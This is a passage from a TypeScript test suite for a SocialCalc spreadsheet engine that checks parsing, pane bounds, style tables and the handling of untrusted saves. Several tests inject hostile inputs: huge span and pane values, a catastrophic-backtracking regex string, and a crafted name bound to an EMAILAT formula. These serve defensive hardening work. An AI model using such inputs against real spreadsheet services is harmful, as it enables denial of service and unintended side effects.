    expect(ss.findCrossSheetRefs()).toEqual(['bare.room_1', 'quoted room', 'single room']);
    expect(ss.findCrossSheetRefs(1)).toEqual(['bare.room_1']);
  });

  describe('sheets a formula makes the evaluator read', () => {
    const SETUP = [
      'set B1 text t book.1',
      'set B2 text t B2',
      'set B3 text t Prices',
      'set B4 value n 4',
      'name define prices B3',
      'name define target B1',
      'name define self ="self"',
      'name define orphan =missing',
      'name define area B1:B2',
    ];

    it.each<[string, string[]]>([
      [`IF(B4>0,"Yes!",'No!')&"book.1"!A1`, ['book.1']],
      ['"say ""hi""!"&Mixed!A1&"mixed!"', ['Mixed']],
      ['#REF!+#value!+#DIV/0!+#two words!+#N/A+later!A1', ['later']],
      ['#REF!!A1+#odd!!A1+#N/A!A1+""!A1', []],
      ['B4-other!A1', ['other']],
      [`B4 - spaced !A1+'it''s' !A1`, ['spaced', "it's"]],
      ['SUM(first!A1:A2,second!(A1),third!total)', ['first', 'second', 'third']],
      ['dash-1!A1', []],
      ['B4-B1!A1+$B$1!A1+B4!A1+B9!A1+OK!A1', []],
      ['B4-target!A1+area!A1', []],
      ['b2!A1+prices!A1', ['b2', 'prices']],
      ['Self!A1+orphan!A1+"book.1"!A1+"Self"!A1', ['book.1', 'Self', 'orphan']],
      [`IF(B4,"Press 'Start!'","Mind 'Stop! Thief!'")`, []],
      ['one!two!A1', []],
      ['"trailing"!', []],
      [`"Don't panic!"&broken!A1`, []],
      ['SUM(unclosed!A1', []],
    ])('%s', (formula, refs) => {
      const edited = createSpreadsheet();
      edited.executeCommand([...SETUP, `set A1 formula ${formula}`].join('\n'));
      expect(edited.findCrossSheetRefs()).toEqual(refs);
      const loaded = createSpreadsheet({ snapshot: edited.createSpreadsheetSave() });
      expect(loaded.findCrossSheetRefs()).toEqual(refs);
    });

    it('ignores text left behind in cells that hold no formula', () => {
      const ss = createSpreadsheet();
      ss.executeCommand(
        ['set A1 constant n 1 one!A1', 'set A2 formula gone!A1', 'set A2 text t plain'].join('\n'),
      );
      expect(ss.findCrossSheetRefs()).toEqual([]);
    });

    it('fills the limit with names defined as formulas last', () => {
      const ss = createSpreadsheet();
      ss.executeCommand([...SETUP, 'set A1 formula self!A1+orphan!A1+other!A1'].join('\n'));
      expect(ss.findCrossSheetRefs(2)).toEqual(['other', 'self']);
    });

    it('evaluates no name and survives one saved without a definition', () => {
      const saved = createSpreadsheet();
      saved.executeCommand('set A1 formula bad!A1+timer!A1+other!A1');
      const ss = createSpreadsheet({
        snapshot: saved
          .createSpreadsheetSave()
          .replace('cell:A1:', 'cell:B1:vtf:n:7:1+1\ncell:A1:')
          .replace(/^sheet:/m, 'name:BAD\nname:TIMER::=EMAILAT(1,"a","b","c")\nsheet:'),
      });
      expect(ss.findCrossSheetRefs()).toEqual(['other', 'timer']);
      expect((ss.exportCell('B1') as { datavalue: number }).datavalue).toBe(7);
    });

    it('deduplicates a repeated external name after reload', () => {
      const saved = createSpreadsheet();
      saved.executeCommand('set A1:A4 formula Prices!A1');
      const ss = createSpreadsheet({ snapshot: saved.createSpreadsheetSave() });
      expect(ss.findCrossSheetRefs()).toEqual(['Prices']);
    });
  });

  it('distinguishes a bare column from a quoted sheet at evaluation time', () => {
    const source = createSpreadsheet();
    source.executeCommand('set B2 value n 42');
    for (const formula of ['a!B2', '"a"!B2']) {
      const ss = createSpreadsheet();
      ss.executeCommand(`set A1 formula ${formula}`);
      const quoted = formula.startsWith('"');
      expect(ss.findCrossSheetRefs()).toEqual(quoted ? ['a'] : []);
      ss.addSiblingSheet('a', source.createSheetSave());
      ss.recalc();
      expect(ss.exportCell('A1')).toMatchObject(quoted ? { datavalue: 42, valuetype: 'n' } : { valuetype: 'e#N/A' });
    }
  });

  it('finds a cross-sheet reference only where `!` is the sheet operator', () => {
    const refs = (formula: string): string[] => {
      const ss = createSpreadsheet();
      ss.executeCommand(`set A1 formula ${formula}`);
      return ss.findCrossSheetRefs();
    };
    expect(refs('IF(B1,"Well done!",\'try again!\')')).toEqual([]);
    expect(refs('"say ""hi""!"&"it\'\'s \'\'a\'\'!"')).toEqual([]);
    expect(refs('"open x!B2')).toEqual([]);
    expect(refs('ISERROR(#REF!+#DIV/0!+#"a"!+#\'b\'!+#c d!)')).toEqual([]);
    expect(refs('#N/A!B2')).toEqual([]);
    expect(refs('""!B2')).toEqual([]);
    // The scan picks up again behind a string or a special value.
    expect(refs('"x!"&"a"!B2+#REF!+"b"!B2')).toEqual(['a', 'b']);
    expect(refs('#n/a+"a"!B2+#Name?+"b"!B2')).toEqual(['a', 'b']);
    // A quoted name is the string as SocialCalc reads it: a quote of either
    // kind ends it, and a doubled quote stands for its second character.
    expect(refs('"a\'!B2&"!"')).toEqual(['a']);
    expect(refs('\'O\'\'Brien\'!B2+"a"\'b\'"c"!B2')).toEqual(["O'Brien", 'a\'b"c']);
    // A chain is not a pair of independent sheet references.
    expect(refs('"a"&"b"!B2+"c"!"d"!B2')).toEqual(['b']);
    expect(refs('"a"&"b"!B2+"c"!B2+"d"!B2')).toEqual(['b', 'c', 'd']);
  });

  it('scans long names and special values in linear time', () => {
    const ss = createSpreadsheet();
    const name = 'a'.repeat(50_000);
    ss.executeCommand(
      [`set A1 formula ${name}`, `set A2 formula "${name}"+${name}+other!A1`].join('\n'),
    );
    const refStart = performance.now();
    expect(ss.findCrossSheetRefs()).toEqual(['other']);
    expect(performance.now() - refStart).toBeLessThan(2000);

    const digits = '1'.repeat(200_000);
    const tokStart = performance.now();
    ss.executeCommand(
      [
        `set B1 formula #${digits}`,
        'set B2 formula #12345678!',
        'set B3 formula #N/A',
        'set B4 formula #name?',
        'set B5 formula #REF!+1',
      ].join('\n'),
    );
    expect(performance.now() - tokStart).toBeLessThan(2000);
    const valuetype = (coord: string) => (ss.exportCell(coord) as { valuetype: string }).valuetype;
    expect(valuetype('B1')).toBe('e#VALUE!');
    expect(valuetype('B2')).toBe('e#NAME?');
    expect(valuetype('B3')).toBe('e#N/A');
    expect(valuetype('B4')).toBe('e#NAME?');
    expect(valuetype('B5')).toBe('e#REF!');
  });

  it('stops skipping hidden columns at grid bounds (1..702)', () => {
    const withinCap = createSpreadsheet();
    withinCap.executeCommand('set C hide yes\npane col 3');
    expect(withinCap.createSpreadsheetSave()).toContain('colpane:1:4:4');

    const last = createSpreadsheet();
    last.executeCommand('set ZZ hide yes\npane col 702');
    expect(last.createSpreadsheetSave()).toContain('colpane:1:51:51');

    const all = createSpreadsheet();
    all.executeCommand('set A:ZZ hide yes\npane col 1');
    expect(all.createSpreadsheetSave()).toContain('colpane:1:51:51');

    const beyond = createSpreadsheet();
    beyond.executeCommand('set ZZ hide yes\npane x 5000\nset A1 text t after');
    expect(beyond.exportCSV()).toContain('after');

    const negative = createSpreadsheet();
    negative.executeCommand('set A hide yes\npane x -10000000000000\nset A1 text t after');
    expect(negative.exportCSV()).toContain('after');

    const visible = createSpreadsheet();
    visible.executeCommand('set ZY hide yes\npane col 701');
    expect(visible.createSpreadsheetSave()).toContain('colpane:1:51:51');
  });

  it('evaluates FACT without an argument-sized loop', () => {
    const evaluate = (formula: string) => {
      const sheet = createSpreadsheet();
      sheet.executeCommand(`set A1 formula ${formula}\nrecalc`);
      const { datavalue, valuetype } = sheet.exportCell('A1') as Record<string, unknown>;
      return { datavalue, valuetype };
    };
    expect(evaluate('FACT(0)')).toEqual({ datavalue: 1, valuetype: 'n' });
    expect(evaluate('FACT(5)')).toEqual({ datavalue: 120, valuetype: 'n' });
    expect(evaluate('FACT(170)')).toEqual({ datavalue: 7.257415615308004e306, valuetype: 'n' });
    expect(evaluate('FACT(171)')).toEqual({ datavalue: 0, valuetype: 'e#NUM!' });
    expect(evaluate('FACT(1e17)')).toEqual({ datavalue: 0, valuetype: 'e#NUM!' });
    expect(evaluate('FACT(1e308)')).toEqual({ datavalue: 0, valuetype: 'e#NUM!' });
  });

  it('bounds the work of stored merge spans', () => {
    const seed = createSpreadsheet().createSpreadsheetSave();
    const withCells = (records: string, sheet = 'sheet:c:1:r:1') =>
      seed.replace('sheet:c:1:r:1\n', `${records}\n${sheet}\n`);

    const merged = createSpreadsheet({
      snapshot: withCells(
        'cell:A1:t:x:colspan:2:rowspan:2\ncell:C1:t:y\ncell:A3:t:z',
        'sheet:c:3:r:3',
      ),
    });
    expect(merged.createSheetHTML()).toContain('id="cell_A1" colspan="2" rowspan="2"');
    merged.executeCommand('insertcol B\ninsertrow A2');
    expect(merged.createSpreadsheetSave()).toContain('cell:A1:t:x:colspan:3:rowspan:3');
    expect(merged.createSheetHTML()).toContain('id="cell_A1" colspan="3" rowspan="3"');

    const canonical = createSpreadsheet({ snapshot: withCells('cell:A1:t:x:colspan:3:rowspan:2') });
    canonical.executeCommand('insertcol B');
    expect(canonical.createSpreadsheetSave()).toContain('cell:A1:t:x:colspan:4:rowspan:2');

    for (const span of [
      'colspan:9007199254740991',
      'rowspan:9007199254740991',
      'colspan:Infinity:rowspan:Infinity',
      'colspan:702:rowspan:1048576',
    ]) {
      const hostile = createSpreadsheet({ snapshot: withCells(`cell:A1:t:x:${span}`) });
      const html = hostile.createSheetHTML();
      expect(html).toContain('id="cell_A1"');
      expect(html).not.toContain('colspan=');
      expect(html).not.toContain('rowspan=');
      hostile.executeCommand('insertrow A2\ninsertcol B\ndeleterow A2\ndeletecol B');
      expect(hostile.exportCSV()).toBe('x\n');
    }

    const viaCommand = createSpreadsheet();
    viaCommand.executeCommand('set A1 all :t:x:colspan:9007199254740991\ninsertrow A2');
    expect(viaCommand.exportCSV()).toBe('x\n');

    const spent = createSpreadsheet({
      snapshot: withCells('cell:A1:t:x:rowspan:400000\ncell:B1:t:y:colspan:2', 'sheet:c:2:r:1'),
    });
    const spentHtml = spent.createSheetHTML();
    expect(spentHtml).toContain('id="cell_A1" rowspan=');
    expect(spentHtml).not.toContain('colspan=');
  });

  it('ignores saved style records that would leave a sparse style table', () => {
    const tables = {
      layout: 'layouts',
      font: 'fonts',
      color: 'colors',
      border: 'borderstyles',
      cellformat: 'cellformats',
      valueformat: 'valueformats',
    } as const;
    const parse = (save: string) => {
      const sheet = new SC.Sheet() as unknown as Record<string, string[]> & {
        ParseSheetSave: (save: string) => void;
      };
      sheet.ParseSheetSave(save);
      return sheet;
    };
    for (const [record, table] of Object.entries(tables)) {
      for (const index of ['80000000', '8e7', '0x4C4B400', '3']) {
        const sheet = parse(
          `version:1.5\ncell:A1:t:hello\nsheet:c:1:r:1\n${record}:1:kept\n${record}:${index}:dropped\n`,
        );
        expect(sheet[table]!.length, `${record}:${index}`).toBe(2);
        expect(sheet[table]![1]).toBe('kept');
      }
    }
    const dense = Array.from({ length: 300 }, (_, i) => `valueformat:${i + 1}:f${i + 1}`);
    const loaded = parse(`version:1.5\n${dense.join('\n')}\nvalueformat:2:again\n`).valueformats!;
    expect(loaded).toHaveLength(301);
    expect(loaded[2]).toBe('again');
    expect(loaded[300]).toBe('f300');

    const exported = createSpreadsheet({
      snapshot: createSpreadsheet()
        .createSpreadsheetSave()
        .replace('sheet:c:1:r:1\n', 'sheet:c:1:r:1\nvalueformat:80000000:x\n'),
    }).exportSheetData();
    expect(exported.valueformats).toHaveLength(0);
  });

  it('takes only columns as sort keys', () => {
    const rows = 'set A1 value n 3\nset A2 value n 1\nset A3 value n 2';
    const sorted = createSpreadsheet();
    sorted.executeCommand(rows);
    sorted.executeCommand('sort A1:A3 A up');
    expect(sorted.exportCSV()).toBe('1\n2\n3\n');

    const errors = vi.spyOn(console, 'error').mockImplementation(() => {});
    try {
      for (const key of ['A'.repeat(300), 'AAA', 'A1']) {
        const sheet = createSpreadsheet();
        sheet.executeCommand(rows);
        sheet.executeCommand(`sort A1:A3 ${key} up`);
        expect(errors).toHaveBeenLastCalledWith(
          'Error in ExecuteSheetCommand:',
          expect.stringMatching(/^Error: Invalid sort column\\n/),
        );
        expect(Object.keys(sheet.exportCells()), key).toEqual(['A1', 'A2', 'A3']);
        expect(sheet.exportCSV(), key).toBe('3\n1\n2\n');
      }
    } finally {
      errors.mockRestore();
    }
  });

  it('reads a saved record that ends before a value as one with an empty value', () => {
    const seed = createSpreadsheet();
    seed.executeCommand('set A1 text t January\nset B1 text t February\nset C1 formula LEN(A1)&"x"');
    const save = seed.createSpreadsheetSave();
    const load = (records: string) => {
      const incoming = save.replace('cell:A1:t:January\n', `${records}\n`);
      expect(incoming).not.toBe(save);
      return createSpreadsheet({ snapshot: incoming });
    };

    const logged: unknown[][] = [];
    const original = console.error;
    console.error = (...args: unknown[]) => logged.push(args);
    try {
      for (const [short, full] of [
        ['cell:A1:t', 'cell:A1:t:'],
        ['cell:A1:v', 'cell:A1:v:'],
        ['cell:A1:vt', 'cell:A1:vt::'],
        ['cell:A1:vt:t', 'cell:A1:vt:t:'],
        ['cell:A1:vt:n', 'cell:A1:vt:n:'],
        ['cell:A1:vtf', 'cell:A1:vtf:::'],
        ['cell:A1:vtf:t', 'cell:A1:vtf:t::'],
        ['cell:A1:vtf:t:x', 'cell:A1:vtf:t:x:'],
        ['cell:A1:vtc:th', 'cell:A1:vtc:th::'],
        ['cell:A1:t:x:ro', 'cell:A1:t:x:ro:'],
        ['cell:A1:t:January:f:1\nfont:1', 'cell:A1:t:January:f:1\nfont:1:'],
        ['cell:A1:vtf:n:1:TOTAL\nname:TOTAL', 'cell:A1:vtf:n:1:TOTAL\nname:TOTAL::'],
      ] as const) {
        const sheet = load(short);
        const expected = load(full);
        expect(sheet.createSheetSave(), short).toBe(expected.createSheetSave());
        expect(sheet.createSheetHTML(), short).toContain('February');
        sheet.recalc();
        expected.recalc();
        expect(sheet.createSheetSave(), short).toBe(expected.createSheetSave());
        expect(sheet.createSheetHTML(), short).toContain('February');
      }

      const commanded = createSpreadsheet();
      commanded.executeCommand('set B1 text t February\nset A1 all :t');
      expect(commanded.exportCell('A1')).toMatchObject({ datatype: 't', datavalue: '' });
      expect(commanded.createSheetHTML()).toContain('February');
    } finally {
      console.error = original;
    }
    expect(logged).toEqual([]);
  });

  it('parses a clipboard text once however often one batch pastes it', () => {
    const namespace = loadSocialCalc();
    const sheet = new HeadlessSpreadsheet(namespace, new namespace.SpreadsheetControl());
    const clipboard = namespace.Clipboard;
    const parse = vi.spyOn(SC.Sheet.prototype, 'ParseSheetSave');
    const errors = vi.spyOn(console, 'error').mockImplementation(() => {});
    try {
      const load = 'loadclipboard cell:A1:t:x\\ncopiedfrom:A1:A1\n';
      sheet.executeCommand(`${load}paste A1 all\npaste B1 all\npaste C2 formulas`);
      expect(parse).toHaveBeenCalledTimes(1);
      expect(clipboard.parsedText).toBeNull();
      expect(clipboard.parsedSheet).toBeNull();
      expect(sheet.exportCSV()).toBe('x,x,\n,,x\n');

      parse.mockClear();
      sheet.executeCommand(
        `${load}paste A1 all\nset D1 text t y\ncopy D1 all\npaste A1 all\npaste A2 all\n` +
          'cut A1 all\npaste B2 all\npaste D2 all',
      );
      expect(parse).toHaveBeenCalledTimes(3);
      expect(sheet.exportCSV()).toBe(',x,,y\ny,y,x,y\n');

      parse.mockClear();
      sheet.executeCommand(
        `loadclipboard cell:A1:t:z\\ncol:A:zz\\ncopiedfrom:A1:A1\n${'paste A1 all\n'.repeat(3)}`,
      );
      expect(parse).toHaveBeenCalledTimes(1);
      expect(errors).toHaveBeenCalledTimes(1);
      expect(sheet.exportCSV()).toBe(',x,,y\ny,y,x,y\n');
    } finally {
      parse.mockRestore();
      errors.mockRestore();
    }
  });

  it('treats missing/malformed default styles and sparse font/layout tables safely', () => {
    const cells = [
      'set A1 text t Hello',
      'set A2 font * * Arial',
      'set A3 layout padding:* * * 9px;vertical-align:*;',
    ];
    const plain = createSpreadsheet();
    plain.executeCommand(cells.join('\n'));
    const html = plain.createSheetHTML();
    expect(html).toContain('Hello');

    const sheet = createSpreadsheet();
    sheet.executeCommand([...cells, 'set sheet defaultfont x', 'set sheet defaultlayout y'].join('\n'));
    expect(sheet.createSheetHTML()).toBe(html);
    const save = sheet.createSpreadsheetSave();
    expect(save).toMatch(/^font:\d+:x$/m);
    expect(save).toMatch(/^layout:\d+:y$/m);
    expect(createSpreadsheet({ snapshot: save }).createSheetHTML()).toBe(html);

    const dangling = plain
      .createSpreadsheetSave()
      .replace(/^sheet:.*$/m, (record) => `${record}:layout:9:font:9`);
    expect(createSpreadsheet({ snapshot: dangling }).createSheetHTML()).toBe(html);

    // Sparse style tables (e.g. font:3 or layout:3 with holes at 1, 2) must not throw.
    const sparse = plain
      .createSpreadsheetSave()
      .replace('sheet:c:1:r:3', 'sheet:c:1:r:3\nfont:3:normal bold 12pt *\nlayout:3:padding:1px 2px 3px 4px;vertical-align:top;');
    expect(createSpreadsheet({ snapshot: sparse }).createSheetHTML()).toContain('Hello');

    const settingsSheet = new SC.Sheet() as unknown as {
      ParseSheetSave: (save: string) => void;
      EncodeSheetAttributes: () => Record<string, { def: boolean; val: string }>;
      EncodeCellAttributes: (coord: string) => Record<string, { def: boolean; val: string }>;
    };
    for (const styles of ['font:1:x\nlayout:1:y\n', '']) {
      settingsSheet.ParseSheetSave(`version:1.5\ncell:A1:t:Hello:f:1:l:1\nsheet:c:1:r:1:layout:1:font:1\n${styles}`);
      for (const attribs of [settingsSheet.EncodeSheetAttributes(), settingsSheet.EncodeCellAttributes('A1')]) {
        for (const name of ['fontfamily', 'fontlook', 'fontsize', 'padtop', 'padleft', 'alignvert']) {
          expect(attribs[name], name).toEqual({ def: true, val: '' });
        }
      }
    }
  });

  it('restores saved editor panes and selections and bounds frozen panes', () => {
    const editor = loadEditorSettings(
      'rowpane:0:1:3\nrowpane:1:4:103\ncolpane:0:2:16\necell:B2\nrange:B2:2:4:2:3',
    );
    expect(editor.context.rowpanes).toEqual([
      { first: 1, last: 3 },
      { first: 4, last: 103 },
    ]);
    expect(editor.context.colpanes).toEqual([{ first: 2, last: 16 }]);
    expect(editor.range).toMatchObject({ hasrange: true, top: 2, bottom: 4, left: 2, right: 3 });
    expect(editor.context.highlights).toMatchObject({ B2: 'cursor', C4: 'range' });

    const wholeSheet = loadEditorSettings('range:A1:1:1000:1:200');
    expect(Object.keys(wholeSheet.context.highlights!)).toHaveLength(200_000);

    for (const setting of [
      'range:A1:1:1:1:1000000000000000',
      'range:A1:1:100000000:1:702',
      'range:A1:1:1001:1:200',
      'range:A1:1:1048577:1:1',
      'range:A1:1:1:1:703',
      'range:A1:3:1:1:1',
      'range:A1:1:1:3:1',
      'range:A1:0:1:1:1',
      'range:A1:1:1.5:1:1',
      'range:A1:1:x:1:1',
      'range:A1:1:Infinity:1:1',
      'range:A1:1:1',
      'rowpane:0:1:1000000000000000',
      'rowpane:0:1000000000:1',
      'rowpane:0:0:1',
      'rowpane:0:1048576:1048577',
      'rowpane:2:1:2',
      'rowpane:4294967290:1:2',
      'rowpane:-1:1:2',
      'rowpane:0.5:1:2',
      'rowpane:0:1',
      'rowpane:0:1:5:9',
      'rowpane:0:1e300:1e300',
      'rowpane:0:Infinity:Infinity',
      'rowpane:x:1:5',
      'colpane:0:1:1000000000000000',
      'colpane:0:702:703',
      'colpane:2:1:2',
      'colpane:0:1e300:1e300',
    ]) {
      const ignored = loadEditorSettings(`${setting}\necell:A1`);
      expect(ignored.context.rowpanes, setting).toEqual([{ first: 1, last: 1 }]);
      expect(ignored.context.colpanes, setting).toEqual([{ first: 1, last: 1 }]);
      expect(ignored.range, setting).toEqual({ hasrange: false });
      expect(ignored.context.highlights, setting).toEqual({ A1: 'cursor' });
    }

    const firstRangeOnly = loadEditorSettings(
      'range:A1:1:1:1:2\n' + 'range:C3:3:1002:3:202\n'.repeat(5000),
    );
    expect(firstRangeOnly.range).toMatchObject({ anchorcoord: 'A1', top: 1, bottom: 1, left: 1, right: 2 });
    expect(firstRangeOnly.context.highlights).toEqual({ A1: 'range', B1: 'range' });

    const panes = (save: string) => save.split('\n').filter((line) => /^(row|col)pane:/.test(line));
    const frozen = ['rowpane:0:1:200', 'rowpane:1:201:201', 'colpane:0:1:50', 'colpane:1:51:51'];
    const sheet = createSpreadsheet();
    sheet.executeCommand('pane row 5\npane col 3');
    expect(panes(sheet.createSpreadsheetSave())).toEqual([
      'rowpane:0:1:4',
      'rowpane:1:5:5',
      'colpane:0:1:2',
      'colpane:1:3:3',
    ]);
    sheet.executeCommand('pane row 1048576\npane col 702');
    expect(panes(sheet.createSpreadsheetSave())).toEqual(frozen);
    sheet.executeCommand('pane row 1\npane col 1');
    expect(panes(sheet.createSpreadsheetSave())).toEqual(['rowpane:0:1:200', 'colpane:0:1:50']);

    const unnamed = createSpreadsheet();
    unnamed.executeCommand('pane diagonal 9999999');
    expect(panes(unnamed.createSpreadsheetSave())).toEqual([
      'rowpane:0:1:1',
      'colpane:0:1:50',
      'colpane:1:51:51',
    ]);
    const hidden = createSpreadsheet();
    hidden.executeCommand('set 5:400 hide yes\nset C:BZ hide yes\npane row 5\npane col 3');
    expect(panes(hidden.createSpreadsheetSave())).toEqual(frozen);

    const clamped = loadEditorSettings(
      'rowpane:0:1:1048575\nrowpane:1:1048576:1048576\ncolpane:0:3:701\ncolpane:1:702:702',
    );
    expect(clamped.context.rowpanes).toEqual([
      { first: 1, last: 200 },
      { first: 1048576, last: 1048576 },
    ]);
    expect(clamped.context.colpanes).toEqual([
      { first: 3, last: 52 },
      { first: 702, last: 702 },
    ]);
  });

  it('opens an untrusted save on the first cell shown, unscrolled and with nothing selected', () => {
    const { Callbacks } = SC as unknown as { Callbacks: { untrustedContent: boolean } };
    const open = (settings: string, sheetSave = '') => {
      const sheetobj = new SC.Sheet() as unknown as { ParseSheetSave: (save: string) => void };
      sheetobj.ParseSheetSave(sheetSave);
      const broken = {
        load: () => {
          throw new Error('broken setting');
        },
      };
      const editor: SavedEditor = { context: { sheetobj }, SettingsCallbacks: { broken } };
      const load = () => SC.LoadEditorSettings(editor, `version:1.0\n${settings}\n`);
      if (settings.endsWith('broken')) expect(load).toThrow('broken setting');
      else load();
      const { rowpanes, colpanes, highlights } = editor.context;
      return { ecell: editor.ecell, range: editor.range, highlights, rowpanes, colpanes };
    };
    const split = (last: number) => [
      { first: 1, last },
      { first: last + 1, last: last + 1 },
    ];
    const atA1 = {
      ecell: { coord: 'A1', row: 1, col: 1 },
      range: { hasrange: false },
      highlights: { A1: 'cursor' },
      rowpanes: [{ first: 1, last: 1 }],
      colpanes: [{ first: 1, last: 1 }],
    };

    Callbacks.untrustedContent = true;
    try {
      for (const settings of [
        '',
        'ecell:A1\nrange:C700:700:9000:3:3',
        'ecell:C3\nrange:C3:3:9000:3:3',
        'ecell:C700',
        'ecell:c700',
        'ecell:C3\necell:C700',
        'rowpane:0:9000:9040\ncolpane:0:3:15\necell:C9000',
        'rowpane:0:9000:9000\nrowpane:1:9001:9040\ncolpane:0:51:51\ncolpane:1:52:60',
        'rowpane:0:9000:9040\necell:C3\necell:C700\nrange:C700:700:9000:3:3\nbroken',
      ]) {
        expect(open(settings), settings).toEqual(atA1);
      }

      for (const settings of [
        'rowpane:0:1:4\nrowpane:1:5:5\ncolpane:0:1:2\ncolpane:1:3:3\necell:A1',
        'rowpane:0:1:4\nrowpane:1:9000:9040\ncolpane:0:1:2\ncolpane:1:30:40\necell:AD9000',
        'rowpane:1:2:9\nrowpane:0:3:4\ncolpane:1:1:1\ncolpane:0:2:2',
      ]) {
        expect(open(settings), settings).toEqual({ ...atA1, rowpanes: split(4), colpanes: split(2) });
      }
      expect(
        open('rowpane:0:1:900\nrowpane:1:901:901\ncolpane:0:1:90\ncolpane:1:91:91\necell:C150'),
      ).toEqual({ ...atA1, rowpanes: split(200), colpanes: split(50) });

      const hidden = 'row:1:hide:yes\nrow:2:hide:yes\ncol:A:hide:yes\nsheet:c:3:r:9';
      const atB3 = { ...atA1, ecell: { coord: 'B3', row: 3, col: 2 }, highlights: { B3: 'cursor' } };
      expect(
        open('rowpane:0:1:3\nrowpane:1:4:4\ncolpane:0:1:2\ncolpane:1:3:3\necell:A1', hidden),
      ).toEqual({ ...atB3, rowpanes: split(3), colpanes: split(2) });
      expect(open('rowpane:1:2:2\ncolpane:1:2:2\necell:A1', hidden)).toEqual(atB3);
    } finally {
      Callbacks.untrustedContent = false;
    }
  });

  it('handles a click on a widget-typed cell as an ordinary click in untrusted content', () => {
    const ui = SC as unknown as {
      Callbacks: { untrustedContent: boolean };
      EditorMouseInfo: { editor: unknown; registeredElements: unknown[] };
      GridMousePosition: () => unknown;
      KeyboardSetFocus: () => void;
      SetMouseMoveUp: () => void;
      ProcessEditorMouseDown: (event: unknown) => void;
    };
    const element = {};
    const RangeRemove = vi.fn();
    const spies = [
      vi.spyOn(ui, 'GridMousePosition').mockReturnValue({ coord: 'B2' }),
      vi.spyOn(ui, 'KeyboardSetFocus').mockImplementation(() => {}),
      vi.spyOn(ui, 'SetMouseMoveUp').mockImplementation(() => {}),
    ];
    ui.EditorMouseInfo.registeredElements.push({
      element,
      editor: {
        state: 'start',
        range: { hasrange: true },
        context: { sheetobj: { cells: { B2: { valuetype: 'ti' } } } },
        toplevel: { getBoundingClientRect: () => ({ left: 0, right: 0, top: 0, bottom: 0 }) },
        MoveECell: (coord: string) => coord,
        EditorMouseRange: () => {},
        RangeRemove,
      },
    });
    const click = () => ui.ProcessEditorMouseDown({ target: element, clientX: 0, clientY: 0 });
    try {
      click();
      expect(RangeRemove).not.toHaveBeenCalled();
      ui.Callbacks.untrustedContent = true;
      click();
      expect(RangeRemove).toHaveBeenCalledOnce();
    } finally {
      ui.Callbacks.untrustedContent = false;
      ui.EditorMouseInfo.registeredElements.pop();
      ui.EditorMouseInfo.editor = null;
      for (const spy of spies) spy.mockRestore();
    }
  });

  it('keeps untokenizable formulas as typed when rewriting coordinates', () => {
    for (const formula of ['A1+{2', '<<<<A1', 'A1&"unterminated', '1e+', '#foo']) {
      expect(SC.OffsetFormulaCoords(formula, 1, 1)).toBe(formula);
      expect(SC.AdjustFormulaCoords(formula, 1, 1, 1, 1)).toBe(formula);
      expect(SC.ReplaceFormulaCoords(formula, { A1: 'C3' })).toBe(formula);
    }
    expect(SC.OffsetFormulaCoords('a1+B2', 1, 1)).toBe('B2+C3');
    expect(SC.AdjustFormulaCoords('a1+B2', 1, 1, 1, 1)).toBe('B2+C3');
    expect(SC.ReplaceFormulaCoords('a1+B2', { A1: 'C3' })).toBe('C3+B2');

    const formula = 'A1+' + '{'.repeat(1000);
    const save = csvToSave(`=${formula}\n`);
    expect(save.length).toBeLessThan(2 * formula.length + 1000);
    const sheet = createSpreadsheet({ snapshot: save });
    expect((sheet.exportCell('A1') as { formula?: string }).formula).toBe(formula);

    sheet.executeCommand(
      'copy A1 formulas\npaste B2 formulas\ninsertrow A1\nmovepaste A2 A3 formulas',
    );
    expect((sheet.exportCell('B3') as { formula?: string }).formula).toBe(formula);
    expect((sheet.exportCell('A3') as { formula?: string }).formula).toBe(formula);
  });

  it('treats SELECT values and save boundaries as literal text', () => {
    const selectSheet = createSpreadsheet();
    selectSheet.executeCommand('set A1 formula SELECT("C++","C,C++")\nset B1 formula 1+1');
    expect((selectSheet.exportCell('A1') as { datavalue: unknown }).datavalue).toBe('C++');
    expect((selectSheet.exportCell('B1') as { datavalue: unknown }).datavalue).toBe(2);

    const source = createSpreadsheet();
    source.executeCommand('set A1 text t kept');
    const snapshot = source
      .createSpreadsheetSave()
      .replaceAll('SocialCalcSpreadsheetControlSave', '(x+x+)+y');
    expect(createSpreadsheet({ snapshot }).exportCSV()).toBe('kept\n');
    const viewer = loadSocialCalc() as unknown as {
      SpreadsheetViewerDecodeSpreadsheetSave(viewer: unknown, save: string): Record<string, unknown>;
    };
    expect(viewer.SpreadsheetViewerDecodeSpreadsheetSave(null, snapshot).sheet).toBeDefined();
  });
});

describe('SocialCalc save line boundaries', () => {
  const BOUNDARY = '--SocialCalcSpreadsheetControlSave';
  const SEPARATORS = ['\r', '\u2028', '\u2029'];

  type SavedCell = { datavalue: unknown; errors?: string };
  const cellsOf = (snapshot: string) =>
    createSpreadsheet({ snapshot }).exportCells() as Record<string, SavedCell>;

  it('saves every kind of line break in a field as the escaped line feed', () => {
    const sheet = createSpreadsheet();
    sheet.executeCommand('set A1 text t x');
    (sheet.exportCells() as Record<string, SavedCell>).A1!.datavalue = 'a\r\nb\rc\u2028d\u2029e\nf';
    const save = sheet.createSpreadsheetSave();
    expect(save).toContain('cell:A1:t:a\\nb\\nc\\nd\\ne\\nf\n');
    expect(cellsOf(save).A1!.datavalue).toBe('a\nb\nc\nd\ne\nf');
  });

  type LiveSheet = Record<'cellformats' | 'valueformats', string[]> & {
    names: unknown;
    cells: Record<string, SavedCell & { formula?: string; cssc?: string }>;
    ParseSheetSave: (save: string) => void;
    CreateSheetSave: () => string;
    ScheduleSheetCommands: (commands: string, saveundo: boolean) => void;
    RecalcSheet: () => void;
    SheetUndo: () => void;
  };
  const engine = createSocialCalcFactory() as unknown as {
    Sheet: new () => LiveSheet;
    EditorSaveEdit: (editor: unknown, text: string) => void;
    TriggerIoAction: Record<
      'CopyFormulaToRange' | 'CopyValueToRange',
      (source: unknown, destination: { col: number; row: number }) => string
    >;
  };
  const load = (save: string) => {
    const sheet = new engine.Sheet();
    sheet.ParseSheetSave(save);
    sheet.RecalcSheet();
    return sheet;
  };
  const held = ({ cells, names, cellformats, valueformats }: LiveSheet) => [
    cells,
    names,
    cellformats.slice(1),
    valueformats.slice(1),
  ];

  it('sorts an uploaded save like the sheet rebuilt from its next save', () => {
    for (const separator of SEPARATORS) {
      for (const records of [
        `cell:A1:t:${separator}c\n`,
        `cell:A1:vtf:t:c:"${separator}c"\n`,
        `cell:A1:vtf:t:c:LABEL\nname:LABEL::="${separator}c"\n`,
